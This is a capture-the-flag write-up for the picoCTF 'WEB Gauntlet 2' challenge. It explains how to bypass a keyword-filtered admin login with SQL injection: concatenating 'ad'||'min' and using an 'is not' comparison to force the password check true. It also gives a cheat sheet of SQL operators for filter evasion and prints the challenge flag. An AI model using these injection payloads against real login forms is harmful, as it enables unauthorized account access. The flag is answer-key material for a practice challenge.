### Challenge Name: [WEB Gauntlet 2]
---

### Description:
>This website looks familiar... Log in as admin Site: [http://mercury.picoctf.net:26215/](http://mercury.picoctf.net:26215/) Filter: [http://mercury.picoctf.net:26215/filter.php](http://mercury.picoctf.net:26215/filter.php)

---

### Solution:

#### 1. Understanding the Challenge:
- The challenge asks us to login as an admin, which suggests that SQL injection or cookie manipulation might be involved.

#### 2. Step-by-Step Solution:
- After the last challenge I read all sorts of of keywords that SQL queries support and more importantly which are not filtered and can be cleverly used in injections from chatgpt and other sources
- I got to know the following
```
SQL INJECTIONS
🔁 Comparison Operators
Operator	Meaning	Example
=	Equal to	'admin' = 'admin'
!= or <>	Not equal to	'admin' != 'guest'
IS	Tests equality (for NULLs)	value IS NULL
IS NOT	Not equal (with NULL)	'a' IS NOT 'b'
LIKE	Pattern match	'admin' LIKE '%d%'
NOT LIKE	Negated pattern match	'admin' NOT LIKE 'root'
IN	In a list of values	'admin' IN ('admin','root')
NOT IN	Not in a list	'user' NOT IN ('a','b')
BETWEEN	Range test	age BETWEEN 18 AND 25
<, >, <=, >=	Greater/smaller comparisons	5 > 3

🔗 Logical Operators
Operator	Meaning	Example
AND	Logical AND	'a' = 'a' AND 'b' = 'b'
OR	Logical OR	'a' = 'a' OR '1'='1'
NOT	Negate condition	NOT 'a' = 'b'
XOR	Exclusive OR (MySQL)	'1' XOR '0' → true

✅ In filtered inputs, IS NOT is a great bypass if OR is blocked.

🎯 Useful SQL Clauses (some get filtered in CTFs)
Keyword	Usage
SELECT	Read data from tables
UNION	Combine results of two queries
FROM	Table source
WHERE	Apply conditions
ORDER BY	Sort results
GROUP BY	Aggregate data
LIMIT	Limit number of rows
OFFSET	Skip rows
HAVING	Post-group filter
```
- Filters: or and true false union like = > < ; -- /* */ admin
- These are the filters these time
- For the username we will use `ad'||'min`. which would work without any issue since || are not filtered
- For the password I learnt some cool tricks
- AND password='something'
- we have to bypass the above condition
- what if we add something after password='xyz' which when combined evaluated to true
- OR could have easily done this but it's filtered, this is where the other tokens come in hand
- We will use is not
```
AND passsword='ok' is not 'abc'
AND    0(false)    is not 'abc' = 1(true)
because 0 which is an integer is not equal to the string 'abc', and now we have
username='admin' AND 1(true)
true AND true = true
```
- We bypassed the login!!!
- ![Screenshot 2025-07-05 180605](Screenshot%202025-07-05%20180605.png)
- Flag = picoCTF{yOu_m4d3_1t_cab35b843fdd6bd889f76566c6279114}